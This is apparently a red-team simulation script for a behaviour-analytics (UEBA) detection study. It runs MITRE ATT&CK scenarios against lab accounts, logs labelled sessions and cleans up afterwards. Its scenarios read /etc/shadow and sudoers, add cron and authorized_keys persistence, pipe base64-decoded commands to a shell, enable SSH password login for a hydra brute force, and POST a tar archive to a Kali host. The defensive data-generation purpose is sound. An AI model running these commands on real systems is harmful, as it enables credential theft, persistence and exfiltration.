#!/usr/bin/env bash
set -euo pipefail

# =============================================================================
# Atomic Red Team & MITRE ATT&CK Simulation Script - Linux v3.0 (Rev v1.2)
# Proyek  : UEBA Sentinel v3.0 (Opsi W-1 · 18 Fitur Linux)
# Target  : LIN-AZURE-01 (pasca-MATURE >= 50 jendela bersih) & LIN-NEW-02 (poisoning)
# Catatan : Skrip ini TERPISAH 100% dari ueba_normal_daemon.py.
#           Gunakan --dry-run untuk memverifikasi alur & format JSON tanpa eksekusi.
# =============================================================================

usage() {
  cat <<'EOF'
Penggunaan:
  sudo bash run_attack_scenario.sh --scenario <A|B|C|C-benign|D|poisoning> --user <akun> [opsi]

Opsi Wajib:
  --scenario <mode>     Pilih mode: A | B | C | C-benign | D | poisoning
  --user <username>     Akun target lokal (mis. lin_user01, lin_user02, lin_user03)

Opsi Tambahan:
  --agent-id <id>       Nama agent Wazuh case-sensitive (default: LIN-AZURE-01;
                        wajib LIN-NEW-02 / non-primary untuk --scenario poisoning)
  --split-role <role>   Peran split Colab: xgb_train | test_known | normal_test |
                        test_zero_day | poisoning_eval (default: test_known;
                        dipaksa otomatis pada C-benign, D, dan poisoning)
  --kali-url <url>      URL HTTP Sink Kali Linux untuk Skenario D
                        (default: http://100.x.y.z:8888/sync)
  --temp-pass <sandi>   Sandi sementara SSH untuk Skenario C (dihapus di cleanup)
  --allow-poison-primary Izinkan uji poisoning di LIN-AZURE-01 (tidak disarankan)
  --dry-run             Cetak rencana sesi SSH & baris JSONL tanpa mengeksekusi payload
  -h, --help            Tampilkan bantuan ini
EOF
}

SCENARIO=""
TARGET_USER=""
AGENT_ID="LIN-AZURE-01"
SPLIT_ROLE="test_known"
KALI_RECEIVER="http://100.x.y.z:8888/sync"
TEMP_SSH_PASS=""
ALLOW_POISON_PRIMARY=false
DRY_RUN=false
LOG_DIR="/var/log/ueba_sim"
LOG_FILE="${LOG_DIR}/attack_sessions.jsonl"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --scenario)             [[ $# -ge 2 ]] || { echo "Argumen --scenario butuh nilai"; exit 1; }; SCENARIO="$2"; shift 2 ;;
    --user)                 [[ $# -ge 2 ]] || { echo "Argumen --user butuh nilai"; exit 1; }; TARGET_USER="$2"; shift 2 ;;
    --agent-id)             [[ $# -ge 2 ]] || { echo "Argumen --agent-id butuh nilai"; exit 1; }; AGENT_ID="$2"; shift 2 ;;
    --split-role)           [[ $# -ge 2 ]] || { echo "Argumen --split-role butuh nilai"; exit 1; }; SPLIT_ROLE="$2"; shift 2 ;;
    --kali-url)             [[ $# -ge 2 ]] || { echo "Argumen --kali-url butuh nilai"; exit 1; }; KALI_RECEIVER="$2"; shift 2 ;;
    --temp-pass)            [[ $# -ge 2 ]] || { echo "Argumen --temp-pass butuh nilai"; exit 1; }; TEMP_SSH_PASS="$2"; shift 2 ;;
    --allow-poison-primary) ALLOW_POISON_PRIMARY=true; shift ;;
    --dry-run)              DRY_RUN=true; shift ;;
    -h|--help)              usage; exit 0 ;;
    *) echo "Argumen tidak dikenal: $1"; usage; exit 1 ;;
  esac
done

[[ -n "$SCENARIO" && -n "$TARGET_USER" ]] || { echo "Wajib isi --scenario dan --user"; usage; exit 1; }
[[ "$TARGET_USER" =~ ^[a-z_][a-z0-9._-]{0,31}$ ]] || { echo "Format --user tidak valid: ${TARGET_USER}"; exit 1; }
[[ "$AGENT_ID" =~ ^[A-Za-z0-9._-]{1,64}$ ]] || { echo "Format --agent-id tidak valid: ${AGENT_ID}"; exit 1; }

case "$SCENARIO" in
  A|B|C|C-benign|D|poisoning) ;;
  *) echo "Skenario tidak dikenal: ${SCENARIO} (pilih A|B|C|C-benign|D|poisoning)"; exit 1 ;;
esac

case "$SPLIT_ROLE" in
  xgb_train|test_known|normal_test|test_zero_day|poisoning_eval) ;;
  *) echo "Nilai --split-role tidak valid: ${SPLIT_ROLE}"; exit 1 ;;
esac

# Kunci isolasi split_role sesuai protokol anti-data leakage
IS_ZERO_DAY=false
case "$SCENARIO" in
  C-benign)  SPLIT_ROLE="normal_test" ;;
  D)         IS_ZERO_DAY=true; SPLIT_ROLE="test_zero_day" ;;
  poisoning) SPLIT_ROLE="poisoning_eval" ;;
esac

if [[ "$DRY_RUN" == "false" && "$EUID" -ne 0 ]]; then
  echo "Jalankan dengan sudo (diperlukan untuk akses sim_key user, drop-in sementara, & cleanup)."
  exit 1
fi

if [[ "$DRY_RUN" == "false" && "$SCENARIO" == "poisoning" && "$AGENT_ID" == "LIN-AZURE-01" && "$ALLOW_POISON_PRIMARY" == "false" ]]; then
  echo "[BLOCKED] Uji poisoning ditujukan untuk LIN-NEW-02, bukan baseline utama LIN-AZURE-01."
  echo "Gunakan --agent-id LIN-NEW-02 (atau --allow-poison-primary bila benar-benar disengaja)."
  exit 1
fi

if [[ "$DRY_RUN" == "false" && "$SCENARIO" == "D" && "$KALI_RECEIVER" == *"100.x.y.z"* ]]; then
  echo "[ERROR] Ganti --kali-url dari placeholder (${KALI_RECEIVER}) ke IP Tailscale Kali Linux yang aktif."
  exit 1
fi

TS_COMPACT="$(date -u +%Y%m%dT%H%M%SZ)"
AGENT_LOWER="$(echo "$AGENT_ID" | tr '[:upper:]' '[:lower:]')"
SESSION_ID="atk-lin-${AGENT_LOWER}-sc${SCENARIO}-${TARGET_USER}-${TS_COMPACT}"
EXP_ID="exp-${TS_COMPACT}-lin-sc${SCENARIO}"
START_UTC="$(date -u +%Y-%m-%dT%H:%M:%SZ)"

SIM_KEY="/home/${TARGET_USER}/.ssh/sim_key"
TEMP_STAGE="/tmp/.cache_sync.tar.gz"
SHM_BIN="/dev/shm/.kworker_sync"
TMP_BIN="/tmp/.cache_check"
CRON_BACKUP="/tmp/.crontab_bak_${TARGET_USER}"
AUTHKEYS_BACKUP="/tmp/.authkeys_bak_${TARGET_USER}"
SSHD_DROPIN="/etc/ssh/sshd_config.d/99-ueba-scen-c-temp.conf"
SUDOERS_DROPIN="/etc/sudoers.d/99-ueba-scen-b-temp"
SUDOERS_TMP="/tmp/.ueba_scen_b_sudoers.tmp"

CRON_BACKED_UP=false
AUTHKEYS_BACKED_UP=false
SSHD_DROPIN_CREATED=false
SUDOERS_DROPIN_CREATED=false
CLEANUP_VERIFIED=false
COMMANDS_EXECUTED=()
EXPECTED_MITRE='[]'
SUBTECH_REF='[]'

# TAHAP 3: GUARANTEED CLEANUP (dipicu saat EXIT, INT, atau TERM)
cleanup() {
  local rc=$?
  if [[ "$DRY_RUN" == "true" ]]; then
    CLEANUP_VERIFIED=true
    return "$rc"
  fi

  local ok=true
  rm -f "$TEMP_STAGE" "$SHM_BIN" "$TMP_BIN" "$SUDOERS_TMP" || ok=false

  if [[ "$SUDOERS_DROPIN_CREATED" == "true" || -f "$SUDOERS_DROPIN" ]]; then
    rm -f "$SUDOERS_DROPIN" || ok=false
  fi

  if [[ "$CRON_BACKED_UP" == "true" && -f "$CRON_BACKUP" ]]; then
    if [[ -s "$CRON_BACKUP" ]]; then
      sudo -u "$TARGET_USER" crontab "$CRON_BACKUP" 2>/dev/null || ok=false
    else
      sudo -u "$TARGET_USER" crontab -r 2>/dev/null || true
    fi
    rm -f "$CRON_BACKUP" || ok=false
  fi

  if [[ "$AUTHKEYS_BACKED_UP" == "true" && -f "$AUTHKEYS_BACKUP" ]]; then
    cp -f "$AUTHKEYS_BACKUP" "/home/${TARGET_USER}/.ssh/authorized_keys" || ok=false
    chown "${TARGET_USER}:${TARGET_USER}" "/home/${TARGET_USER}/.ssh/authorized_keys" || ok=false
    chmod 600 "/home/${TARGET_USER}/.ssh/authorized_keys" || ok=false
    rm -f "$AUTHKEYS_BACKUP" || ok=false
  fi

  if [[ "$SSHD_DROPIN_CREATED" == "true" || -f "$SSHD_DROPIN" ]]; then
    rm -f "$SSHD_DROPIN" || ok=false
    if [[ "$SSHD_DROPIN_CREATED" == "true" ]]; then
      usermod -p '*' "$TARGET_USER" 2>/dev/null || ok=false
      systemctl reload ssh 2>/dev/null || systemctl reload sshd 2>/dev/null || ok=false
    fi
  fi

  if [[ -e "$TEMP_STAGE" || -e "$SHM_BIN" || -e "$TMP_BIN" || -e "$SUDOERS_DROPIN" || -e "$SSHD_DROPIN" ]]; then
    ok=false
  fi

  CLEANUP_VERIFIED="$ok"
  return "$rc"
}
trap cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM

record_cmds_from_script() {
  local script_body="$1"
  while IFS= read -r line; do
    local trimmed
    trimmed="$(echo "$line" | sed -e 's/^[[:space:]]*//' -e 's/[[:space:]]*$//')"
    [[ -z "$trimmed" || "$trimmed" == \#* || "$trimmed" == sleep\ * ]] && continue
    COMMANDS_EXECUTED+=("$trimmed")
  done <<< "$script_body"
}

run_single_session() {
  local script_body="$1"
  record_cmds_from_script "$script_body"
  if [[ "$DRY_RUN" == "true" ]]; then
    echo "=== [DRY-RUN SINGLE SSH SESSION: ${TARGET_USER}@127.0.0.1 (-i ${SIM_KEY})] ==="
    echo "$script_body"
    echo "=== [END DRY-RUN] ==="
  else
    [[ -f "$SIM_KEY" ]] || { echo "[ERROR] Key tidak ditemukan: ${SIM_KEY}"; exit 1; }
    ssh -i "$SIM_KEY" -o IdentitiesOnly=yes -o BatchMode=yes -o StrictHostKeyChecking=no \
      "${TARGET_USER}@127.0.0.1" bash -s <<< "$script_body" || true
  fi
}

emit_ground_truth() {
  local end_utc
  end_utc="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
  local cmd_json
  if command -v python3 >/dev/null 2>&1 && python3 -c "" >/dev/null 2>&1; then
    cmd_json="$(python3 - "${COMMANDS_EXECUTED[@]}" <<'PY'
import json, sys
print(json.dumps(sys.argv[1:], ensure_ascii=False))
PY
)"
  else
    local first=true item esc
    cmd_json="["
    for item in "${COMMANDS_EXECUTED[@]}"; do
      esc="${item//\\/\\\\}"
      esc="${esc//\"/\\\"}"
      if [[ "$first" == "true" ]]; then
        cmd_json="${cmd_json}\"${esc}\""
        first=false
      else
        cmd_json="${cmd_json},\"${esc}\""
      fi
    done
    cmd_json="${cmd_json}]"
  fi

  local json_line
  json_line="{\"session_id\":\"${SESSION_ID}\",\"experiment_id\":\"${EXP_ID}\",\"agent_id\":\"${AGENT_ID}\",\"os_type\":\"linux\",\"user_id\":\"${TARGET_USER}\",\"scenario_id\":\"Scenario_${SCENARIO}\",\"split_role\":\"${SPLIT_ROLE}\",\"is_zero_day\":${IS_ZERO_DAY},\"start_utc\":\"${START_UTC}\",\"end_utc\":\"${end_utc}\",\"commands_executed\":${cmd_json},\"expected_mitre\":${EXPECTED_MITRE},\"mitre_subtechniques_ref\":${SUBTECH_REF},\"cleanup_verified\":${CLEANUP_VERIFIED},\"dry_run\":${DRY_RUN}}"

  if [[ "$DRY_RUN" == "true" ]]; then
    echo "$json_line"
  else
    printf '%s\n' "$json_line" >> "$LOG_FILE"
    echo "[OK] Ground truth ditulis ke ${LOG_FILE} (session_id=${SESSION_ID}, cleanup_verified=${CLEANUP_VERIFIED})"
  fi
}

# TAHAP 1: CHECK PREREQS
if ! id "$TARGET_USER" >/dev/null 2>&1; then
  if [[ "$DRY_RUN" == "true" ]]; then
    echo "[DRY-RUN NOTE] User '${TARGET_USER}' tidak ada di host lokal ini; validasi dilewati pada mode --dry-run."
  else
    echo "[ERROR] User '${TARGET_USER}' tidak ditemukan."
    exit 1
  fi
fi

if [[ "$DRY_RUN" == "false" ]]; then
  mkdir -p "$LOG_DIR"
  chmod 750 "$LOG_DIR"
  touch "$LOG_FILE"
  chmod 640 "$LOG_FILE"
fi

# TAHAP 2: ATOMIC EXECUTION (1 Sesi SSH Tunggal per Skenario)
SESSION_SCRIPT=""

case "$SCENARIO" in
  A)
    EXPECTED_MITRE='["T1548.003","T1087.001","T1046"]'
    SUBTECH_REF='["T1548.003","T1087.001","T1046","T1049","T1083"]'
    SESSION_SCRIPT=$(cat <<'EOF'
sudo -n -l || true
sleep 5
sudo -n cat /etc/shadow || true
sleep 6
id -a
whoami
cat /etc/passwd | head -n 15
sleep 5
ss -tulpn || true
sleep 5
find / -perm -4000 2>/dev/null | head -n 20 || true
EOF
)
    run_single_session "$SESSION_SCRIPT"
    ;;

  B)
    EXPECTED_MITRE='["T1003.008","T1552.004","T1560.001"]'
    SUBTECH_REF='["T1003.008","T1552.004","T1560.001"]'
    PEER_KEY_PATH="/home/lin_user01/.ssh/authorized_keys"
    if [[ "$TARGET_USER" == "lin_user01" ]]; then
      PEER_KEY_PATH="/home/lin_user03/.ssh/authorized_keys"
    fi
    if [[ "$DRY_RUN" == "true" ]]; then
      echo "[DRY-RUN] Pasang ${SUDOERS_DROPIN} (${TARGET_USER} ALL=(root) NOPASSWD: /usr/bin/cat, /bin/cat) tervalidasi visudo -cf, lalu hapus di trap cleanup."
    else
      cat > "$SUDOERS_TMP" <<EOF_SUDO
${TARGET_USER} ALL=(root) NOPASSWD: /usr/bin/cat, /bin/cat
EOF_SUDO
      chmod 0440 "$SUDOERS_TMP"
      visudo -cf "$SUDOERS_TMP" >/dev/null
      mv -f "$SUDOERS_TMP" "$SUDOERS_DROPIN"
      SUDOERS_DROPIN_CREATED=true
    fi
    SESSION_SCRIPT=$(cat <<EOF
sudo cat /etc/shadow | head -n 5
sleep 5
sudo cat /etc/sudoers | head -n 10
sleep 5
sudo cat ${PEER_KEY_PATH} || true
sleep 6
tar -czf ${TEMP_STAGE} /etc/passwd /etc/hosts
EOF
)
    run_single_session "$SESSION_SCRIPT"
    ;;

  C)
    EXPECTED_MITRE='["T1110","T1087.001","T1046"]'
    SUBTECH_REF='["T1110.001","T1078.003","T1087.001","T1046"]'
    COMMANDS_EXECUTED=(
      "sshd drop-in ${SSHD_DROPIN} (Match User ${TARGET_USER} Address 100.64.0.0/10)"
      "Kali hydra SSH brute force + valid password logon"
      "id -a; cat /etc/passwd | head -n 10; ss -tulpn"
    )
    if [[ "$DRY_RUN" == "true" ]]; then
      echo "[DRY-RUN] Buat ${SSHD_DROPIN} (Match User ${TARGET_USER} Address 100.64.0.0/10 -> PasswordAuthentication yes), setel sandi sementara, validasi sshd -t, tunggu hydra + login SSH dari Kali, lalu hapus drop-in & kunci ulang usermod -p '*' di cleanup."
    else
      [[ -n "$TEMP_SSH_PASS" ]] || { echo "[ERROR] Skenario C memerlukan --temp-pass <sandi_sementara>"; exit 1; }
      cat > "$SSHD_DROPIN" <<EOF
Match User ${TARGET_USER} Address 100.64.0.0/10
    PasswordAuthentication yes
    KbdInteractiveAuthentication yes
EOF
      chmod 600 "$SSHD_DROPIN"
      if ! sshd -t; then
        rm -f "$SSHD_DROPIN"
        echo "[ERROR] Validasi sshd -t gagal; drop-in dibatalkan demi keamanan SSH."
        exit 1
      fi
      SSHD_DROPIN_CREATED=true
      echo "${TARGET_USER}:${TEMP_SSH_PASS}" | chpasswd
      systemctl reload ssh 2>/dev/null || systemctl reload sshd
      echo "[READY] Jalankan hydra + login SSH + recon (id -a; cat /etc/passwd | head -n 10; ss -tulpn) dari Kali Linux ke ${TARGET_USER} sekarang."
      echo "Tekan ENTER di sini setelah sesi Kali selesai untuk memicu cleanup otomatis..."
      read -r _
    fi
    ;;

  C-benign)
    EXPECTED_MITRE='[]'
    SUBTECH_REF='[]'
    SESSION_SCRIPT=$(cat <<'EOF'
cd "$HOME"
git status 2>/dev/null || ls -la "$HOME"
sleep 8
python3 --version
sleep 8
ls -la "$HOME" >/dev/null
EOF
)
    run_single_session "$SESSION_SCRIPT"
    ;;

  D)
    EXPECTED_MITRE='["T1059.004","T1027","T1053.003","T1098.004","T1560.001","T1041"]'
    SUBTECH_REF='["T1059.004","T1027","T1053.003","T1098.004","T1560.001","T1041"]'
    if [[ "$DRY_RUN" == "false" ]]; then
      sudo -u "$TARGET_USER" crontab -l > "$CRON_BACKUP" 2>/dev/null || : > "$CRON_BACKUP"
      CRON_BACKED_UP=true
      if [[ -f "/home/${TARGET_USER}/.ssh/authorized_keys" ]]; then
        cp -f "/home/${TARGET_USER}/.ssh/authorized_keys" "$AUTHKEYS_BACKUP"
        AUTHKEYS_BACKED_UP=true
      fi
    fi
    # Pisahkan tar dan curl menjadi 2 langkah terpisah (tanpa &&) agar auditd execve merekam kedua proctitle bersih
    SESSION_SCRIPT=$(cat <<EOF
printf '#!/bin/sh\nuname -a\n' > ${SHM_BIN}
chmod +x ${SHM_BIN}
${SHM_BIN}
sleep 5
echo 'aWQ7IHVuYW1lIC1h' | base64 -d | sh
sleep 5
(crontab -l 2>/dev/null; echo '*/30 * * * * /bin/true # sync-check') | crontab -
sleep 5
echo '# sync-key-temp' >> "\$HOME/.ssh/authorized_keys"
sleep 5
tar -czf ${TEMP_STAGE} /etc/hosts
sleep 5
curl -s -X POST -F "file=@${TEMP_STAGE}" "${KALI_RECEIVER}" >/dev/null || true
EOF
)
    run_single_session "$SESSION_SCRIPT"
    ;;

  poisoning)
    EXPECTED_MITRE='["T1548.003","T1087.001","T1046","T1059.004"]'
    SUBTECH_REF='["T1548.003","T1087.001","T1046","T1059.004"]'
    SESSION_SCRIPT=$(cat <<EOF
sudo -n -l || true
sleep 5
id -a
cat /etc/passwd | head -n 10
sleep 5
ss -tulpn || true
sleep 5
printf '#!/bin/sh\nuname -a\n' > ${TMP_BIN}
chmod +x ${TMP_BIN}
${TMP_BIN}
EOF
)
    run_single_session "$SESSION_SCRIPT"
    ;;
esac

cleanup
trap - EXIT INT TERM
emit_ground_truth
